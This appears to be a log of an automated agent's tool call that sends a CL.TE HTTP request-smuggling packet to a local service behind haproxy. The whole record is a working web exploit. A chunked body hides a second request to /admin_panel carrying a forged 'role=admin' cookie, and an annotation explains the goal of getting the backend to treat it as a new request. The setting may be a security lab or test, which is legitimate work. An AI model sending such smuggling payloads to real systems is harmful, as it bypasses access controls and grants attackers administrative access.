# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"多 chunk 构造: 第一 chunk 为合法登录表单(27字节, 与服务端CL一致), 第二 chunk 藏入 GET /admin_panel; 观测 haproxy 按 CL 截断后是否把第二 chunk 内容留给后端当新请求","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":2048,"packet":"POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n1b\r\nusername=test\u0026password=test\r\n5e\r\nGET /admin_panel HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nCookie: role=admin\r\n\r\n0\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":8},"identifier":"clte_multi_chunk_admin"}
```

